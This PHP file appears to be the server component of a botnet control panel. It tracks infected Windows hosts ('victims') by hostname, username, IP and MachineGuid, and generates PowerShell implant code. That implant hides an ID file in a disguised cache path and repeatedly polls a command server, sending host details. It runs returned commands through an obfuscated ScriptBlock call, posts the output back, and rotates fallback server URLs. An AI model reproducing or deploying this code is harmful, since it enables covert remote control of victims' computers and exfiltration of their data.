<?php
// bot_agent. Loaded only from app/config.php.
if (PHP_SAPI !== 'cli' && isset($_SERVER['SCRIPT_FILENAME']) && @realpath((string)$_SERVER['SCRIPT_FILENAME']) === @realpath(__FILE__)) {
    http_response_code(404);
    exit;
}
/** Victim IP as seen by the VPS nginx, not Cloudflare/panel origin. */
function bot_agent_client_ip(array $pool): string {
    if (!cfmd_request_peer_is_trusted_proxy()) {
        return function_exists('get_client_ip') ? get_client_ip() : bot_normalize_ip(get_direct_remote_addr());
    }
    $skip = bot_bridge_skip_ips($pool);
    $candidates = [];
    $push = static function (string $raw) use (&$candidates): void {
        foreach (explode(',', $raw) as $part) {
            $ip = bot_normalize_ip($part);
            if ($ip !== '' && !in_array($ip, $candidates, true)) {
                $candidates[] = $ip;
            }
        }
    };
    $push((string)($_SERVER['HTTP_X_CFMD_CLIENT'] ?? ''));
    $xffParts = array_reverse(array_map('trim', explode(',', (string)($_SERVER['HTTP_X_FORWARDED_FOR'] ?? ''))));
    $push(implode(',', $xffParts));
    $push((string)($_SERVER['HTTP_X_REAL_IP'] ?? ''));
    $pick = static function (array $ips, array $skip, bool $publicOnly) {
        foreach ($ips as $ip) {
            if (isset($skip[$ip])) {
                continue;
            }
            if ($publicOnly && !filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
                continue;
            }
            if (filter_var($ip, FILTER_VALIDATE_IP)) {
                return $ip;
            }
        }
        return '';
    };
    $ip = $pick($candidates, $skip, true);
    if ($ip !== '') {
        return $ip;
    }
    $ip = $pick($candidates, $skip, false);
    if ($ip !== '') {
        return $ip;
    }
    return function_exists('get_client_ip') ? get_client_ip() : '';
}



function bot_agent_sanitize_machine_id(string $mid): string {
    $mid = trim($mid);
    $mid = preg_replace('/[^a-zA-Z0-9-]/', '', $mid) ?? '';
    return substr($mid, 0, 64);
}



function bot_agent_seen_dir(): string {
    $root = defined('CFMD_ROOT') ? CFMD_ROOT : dirname(__DIR__, 2);
    $d = $root . '/storage/bot_seen';
    if (!is_dir($d)) {
        @mkdir($d, 0755, true);
    }
    return $d;
}



function bot_agent_seen_mark(string $aid): void {
    $aid = preg_replace('/[^a-zA-Z0-9]/', '', $aid) ?? '';
    if ($aid === '') {
        return;
    }
    $f = bot_agent_seen_dir() . '/' . $aid;
    $tmp = $f . '.' . getmypid() . '.' . (string)mt_rand(10, 99) . '.tmp';
    @file_put_contents($tmp, (string)time());
    if (is_file($tmp)) {
        @rename($tmp, $f);
        @unlink($tmp);
    }
}



function bot_agent_seen_ts(string $aid): int {
    $aid = preg_replace('/[^a-zA-Z0-9]/', '', $aid) ?? '';
    if ($aid === '') {
        return 0;
    }
    $raw = @file_get_contents(bot_agent_seen_dir() . '/' . $aid);
    if (!is_string($raw) || $raw === '') {
        return 0;
    }
    $n = (int)trim($raw);
    return $n > 0 ? $n : 0;
}



function bot_agent_seen_apply(array $a): array {
    $aid = preg_replace('/[^a-zA-Z0-9]/', '', (string)($a['id'] ?? '')) ?? '';
    $ts = bot_agent_seen_ts($aid);
    if ($ts > 0) {
        $a['last_seen'] = date('Y-m-d H:i:s', $ts);
    }
    $a['online'] = bot_agent_online((string)($a['last_seen'] ?? ''), 420, $aid) ? 1 : 0;
    return $a;
}



function bot_agent_find_by_machine(PDO $pdo, string $poolTok, string $host, string $user, string $exceptId = '', string $ip = '', string $mid = ''): string {
    return '';
    $mid = bot_agent_sanitize_machine_id($mid);
    if ($poolTok === '') {
        return '';
    }
    // machine_id alone is not unique: cloned VMs share MachineGuid.
    // Only reuse when the PC name matches too.
    if ($mid !== '' && $host !== '') {
        if ($exceptId !== '') {
            $st = $pdo->prepare("
                SELECT id FROM bot_agents
                WHERE pool_token = ? AND machine_id = ? AND hostname = ? AND id != ?
                ORDER BY last_seen DESC LIMIT 1
            ");
            $st->execute([$poolTok, $mid, $host, $exceptId]);
        } else {
            $st = $pdo->prepare("
                SELECT id FROM bot_agents
                WHERE pool_token = ? AND machine_id = ? AND hostname = ?
                ORDER BY last_seen DESC LIMIT 1
            ");
            $st->execute([$poolTok, $mid, $host]);
        }
        $foundId = preg_replace('/[^a-zA-Z0-9]/', '', (string)($st->fetchColumn() ?: '')) ?? '';
        if ($foundId !== '') {
            return $foundId;
        }
    }
    // Same hostname+user is NOT an identity — CLEANW11/admin is a default VM name.
    // Only reuse a row when IP matches too.
    if ($host === '' || $user === '' || $ip === '') {
        return '';
    }
    if ($exceptId !== '') {
        $st = $pdo->prepare("
            SELECT id FROM bot_agents
            WHERE pool_token = ? AND hostname = ? AND username = ? AND ip = ? AND id != ?
            ORDER BY last_seen DESC LIMIT 1
        ");
        $st->execute([$poolTok, $host, $user, $ip, $exceptId]);
    } else {
        $st = $pdo->prepare("
            SELECT id FROM bot_agents
            WHERE pool_token = ? AND hostname = ? AND username = ? AND ip = ?
            ORDER BY last_seen DESC LIMIT 1
        ");
        $st->execute([$poolTok, $host, $user, $ip]);
    }
    return preg_replace('/[^a-zA-Z0-9]/', '', (string)($st->fetchColumn() ?: '')) ?? '';
}



function bot_agent_drop_dupes(PDO $pdo, string $poolTok, string $keepId, string $host, string $user, string $ip = '', string $mid = ''): void {
    return;
    if ($poolTok === '' || $keepId === '') {
        return;
    }
    $ids = [];
    $mid = bot_agent_sanitize_machine_id($mid);
    if ($mid !== '' && $host !== '') {
        $st = $pdo->prepare("
            SELECT id FROM bot_agents
            WHERE pool_token = ? AND machine_id = ? AND hostname = ? AND id != ?
        ");
        $st->execute([$poolTok, $mid, $host, $keepId]);
        $ids = array_merge($ids, $st->fetchAll(PDO::FETCH_COLUMN) ?: []);
    }
    if ($host !== '' && $user !== '' && $ip !== '') {
        $st = $pdo->prepare("
            SELECT id FROM bot_agents
            WHERE pool_token = ? AND hostname = ? AND username = ? AND ip = ? AND id != ?
        ");
        $st->execute([$poolTok, $host, $user, $ip, $keepId]);
        $ids = array_merge($ids, $st->fetchAll(PDO::FETCH_COLUMN) ?: []);
    }
    $ids = array_values(array_unique(array_filter($ids)));
    if (!$ids) {
        return;
    }
    $job = $pdo->prepare("DELETE FROM bot_jobs WHERE agent_id = ?");
    $del = $pdo->prepare("DELETE FROM bot_agents WHERE id = ? AND pool_token = ?");
    foreach ($ids as $old) {
        $old = preg_replace('/[^a-zA-Z0-9]/', '', (string)$old) ?? '';
        if ($old === '' || $old === $keepId) {
            continue;
        }
        $job->execute([$old]);
        $del->execute([$old, $poolTok]);
    }
}



function bot_agent_sanitize_build_tag(string $tag): string {
    $tag = trim($tag);
    $tag = preg_replace('/[^a-zA-Z0-9._-]/', '', $tag) ?? '';
    return substr($tag, 0, 32);
}



/** One card per install. Client id wins; MachineGuid never merges different hostnames. */
function bot_agent_touch(PDO $pdo, string $poolTok, string $aid, string $host, string $user, string $os, string $ip, string $tag = '', string $mid = ''): string {
    $poolTok = preg_replace('/[^A-Za-z0-9]/', '', $poolTok) ?? '';
    $aid = preg_replace('/[^a-zA-Z0-9]/', '', $aid) ?? '';
    $host = substr(trim($host), 0, 120);
    $user = substr(trim($user), 0, 80);
    $os = substr(trim($os), 0, 120);
    $ip = substr(trim($ip), 0, 64);
    $tag = bot_agent_sanitize_build_tag($tag);
    $mid = bot_agent_sanitize_machine_id($mid);
    if ($poolTok === '') {
        return '';
    }
    $existing = false;
    $row = null;
    if ($aid !== '') {
        $chk = $pdo->prepare("
            SELECT pool_token, hostname, username, os, ip,
                   COALESCE(machine_id,'') AS machine_id,
                   COALESCE(build_tag,'') AS build_tag,
                   last_seen
            FROM bot_agents WHERE id = ? LIMIT 1
        ");
        try {
            $chk->execute([$aid]);
            $row = $chk->fetch(PDO::FETCH_ASSOC);
        } catch (Throwable $e) {
            $chk = $pdo->prepare("SELECT pool_token, hostname FROM bot_agents WHERE id = ? LIMIT 1");
            $chk->execute([$aid]);
            $row = $chk->fetch(PDO::FETCH_ASSOC);
            if ($row) {
                $row['machine_id'] = '';
            }
        }
        if ($row && (string)($row['pool_token'] ?? '') === $poolTok) {
            $existing = true;
            $oldIp = substr(trim((string)($row['ip'] ?? '')), 0, 64);
            if ($ip !== '' && $oldIp !== '' && $ip !== $oldIp) {
                $seenAge = 9999;
                $rawSeen = trim((string)($row['last_seen'] ?? ''));
                if ($rawSeen !== '') {
                    foreach ([strtotime($rawSeen), strtotime($rawSeen . ' UTC')] as $t) {
                        if ($t === false) {
                            continue;
                        }
                        $a = time() - $t;
                        if ($a >= -2 && $a < $seenAge) {
                            $seenAge = $a;
                        }
                    }
                }
                // Only split when this is a different PC (host+guid differ). IP flap via VPS/XFF must keep the card.
                $sameHost = $host !== '' && strcasecmp($host, (string)($row['hostname'] ?? '')) === 0;
                $sameMid = $mid !== '' && strcasecmp($mid, (string)($row['machine_id'] ?? '')) === 0;
                if ($seenAge >= 0 && $seenAge <= 4 && !$sameHost && !$sameMid) {
                    $aid = '';
                    $existing = false;
                    $row = null;
                }
            }
        } elseif ($row) {
            $aid = '';
        }
        // No row: keep client id and insert a new card (do not merge by MachineGuid).
    }
    if ($aid === '') {
        $aid = bot_agent_find_by_machine($pdo, $poolTok, $host, $user, '', $ip, $mid);
        if ($aid !== '') {
            $existing = true;
        }
    }
    if ($aid === '' || !$existing) {
        if ($aid === '') {
            $aid = bin2hex(random_bytes(12));
        }
        try {
            $pdo->prepare("
                INSERT INTO bot_agents (id, pool_token, hostname, username, os, ip, build_tag, machine_id, last_seen)
                VALUES (?,?,?,?,?,?,?,?,datetime('now'))
            ")->execute([$aid, $poolTok, $host, $user, $os, $ip, $tag, $mid]);
        } catch (Throwable $e) {
            try {
                $pdo->prepare("
                    INSERT INTO bot_agents (id, pool_token, hostname, username, os, ip, last_seen)
                    VALUES (?,?,?,?,?,?,datetime('now'))
                ")->execute([$aid, $poolTok, $host, $user, $os, $ip]);
            } catch (Throwable $e2) {
                $existing = true;
            }
        }
        if (!$existing) {
            bot_agent_seen_mark($aid);
            return $aid;
        }
    }
    $prev = is_array($row) ? $row : [];
    $needMeta = ($host !== '' && $host !== (string)($prev['hostname'] ?? ''))
        || ($user !== '' && $user !== (string)($prev['username'] ?? ''))
        || ($os !== '' && $os !== (string)($prev['os'] ?? ''))
        || ($ip !== '' && $ip !== (string)($prev['ip'] ?? ''))
        || ($tag !== '' && $tag !== (string)($prev['build_tag'] ?? ''))
        || ($mid !== '' && $mid !== (string)($prev['machine_id'] ?? ''));
    if ($needMeta) {
        try {
            $pdo->prepare("
                UPDATE bot_agents
                SET hostname = CASE WHEN ? != '' THEN ? ELSE hostname END,
                    username = CASE WHEN ? != '' THEN ? ELSE username END,
                    os = CASE WHEN ? != '' THEN ? ELSE os END,
                    ip = CASE WHEN ? != '' THEN ? ELSE ip END,
                    build_tag = CASE WHEN ? != '' THEN ? ELSE build_tag END,
                    machine_id = CASE WHEN ? != '' THEN ? ELSE machine_id END
                WHERE id = ? AND pool_token = ?
            ")->execute([$host, $host, $user, $user, $os, $os, $ip, $ip, $tag, $tag, $mid, $mid, $aid, $poolTok]);
        } catch (Throwable $e) {
        }
    }
    bot_agent_seen_mark($aid);
    return $aid;
}



function bot_agent_resilient_prefix(string $discExpr, string $fbExpr): string {
    $fn = 'function bRf{param($d,$f);try{$t=(irm $d)-split [char]10;$u=@();'
        . 'foreach($l in $t){$l=$l.Trim();if($l -match \'^sync:(.+)\'){$u+=$Matches[1].Trim()}'
        . 'elseif($l -match \'^https?://.+/bot/.+/s\'){$u+=$l.Trim()}};if($u.Count -gt 0){return $u}}catch{};return $f};';
    return '$dc=' . $discExpr . ';$fb=' . $fbExpr . ';$gi=0;$gr=0;$gl=@();' . $fn
        . '$gl=bRf $dc $fb;if($gl.Count -eq 0){$gl=$fb};if($gl.Count -eq 0){return};'
        . '$gi=0;$s=$gl[0];';
}



function bot_agent_resilient_catch(): string {
    return '$gr++;if($gr -ge 3){$gr=0;$gl=bRf $dc $fb;if($gl.Count -eq 0){$gl=$fb};$gi++};'
        . 'if($gl.Count -gt 0){$gi=$gi%$gl.Count;$s=$gl[$gi]}';
}



function bot_agent_slim_loop(bool $resilient = false, array $vars = []): string {
    $vs = $vars['sync'] ?? '$s';
    $vi = $vars['id'] ?? '$i';
    $vr = $vars['resp'] ?? '$' . bot_ps_ident();
    $vo = $vars['out'] ?? '$' . bot_ps_ident();
    $catch = $resilient ? ('catch{' . bot_agent_resilient_catch() . '}') : 'catch{}';
    $sleep = random_int(1, 3);
    $vm = $vars['mid'] ?? '$' . bot_ps_ident();
    return $vm . '=try{(gp HKLM:\\SOFTWARE\\Microsoft\\Cryptography -EA 0).MachineGuid}catch{\'\'};if(' . $vm . '){' . $vm . '=' . $vm . '+\'-\'+$env:COMPUTERNAME};'
        . '$__idf=Join-Path $env:LOCALAPPDATA \'Microsoft\\Windows\\Caches\\ieid\';if(-not ' . $vi . '){try{' . $vi . '=[string](Get-Content -LiteralPath $__idf -EA 0)}catch{}};'
        . 'while(1){try{' . $vr . '=irm ' . $vs . ' -Method POST -Body @{a="p";i=' . $vi
        . ';h=$env:COMPUTERNAME;u=$env:USERNAME;o=$env:OS;m=' . $vm . '};'
        . 'if(' . $vr . '.i){' . $vi . '=[string]' . $vr . '.i;try{[IO.File]::WriteAllText($__idf,' . $vi . ')}catch{}};'
        . 'if(' . $vr . '.c){' . $vo . '=try{& ([type](' . "('Scr'+'iptBlock')" . '))::Create([string]' . $vr . '.c) 2>&1|Out-String}catch{$_|Out-String};'
        . 'if(' . $vo . '.Length -gt 80000){' . $vo . '=' . $vo . '.Substring(0,80000)};'
        . 'irm ' . $vs . ' -Method POST -Body @{a="o";i=' . $vi . ';j=' . $vr . '.j;o=' . $vo . '}}}' . $catch
        . ';Start-Sleep ' . $sleep . '}';
}



function bot_agent_mark_dex(PDO $pdo, string $aid, string $flag): void {
    $aid = preg_replace('/[^a-zA-Z0-9]/', '', $aid) ?? '';
    if ($aid === '') {
        return;
    }
    try {
        if ($flag === 'file') {
            $pdo->prepare("UPDATE bot_agents SET flag = 'file', dex_at = datetime('now') WHERE id = ?")->execute([$aid]);
        } elseif ($flag === 'wait') {
            $pdo->prepare("UPDATE bot_agents SET flag = CASE WHEN flag = 'file' THEN flag ELSE 'wait' END WHERE id = ?")->execute([$aid]);
        }
    } catch (Throwable $e) {
    }
}



function bot_agent_online(string $lastSeen, int $sec = 420, string $aid = ''): bool {
    if ($aid !== '') {
        $ts = bot_agent_seen_ts($aid);
        if ($ts > 0 && (time() - $ts) <= $sec) {
            return true;
        }
    }
    $raw = trim($lastSeen);
    if ($raw === '') {
        return false;
    }
    $now = time();
    $best = null;
    foreach ([strtotime($raw), strtotime($raw . ' UTC')] as $t) {
        if ($t === false) {
            continue;
        }
        $age = $now - $t;
        if ($age < -180) {
            continue;
        }
        if ($best === null || abs($age) < abs($best)) {
            $best = $age;
        }
    }
    return $best !== null && $best <= $sec;
}
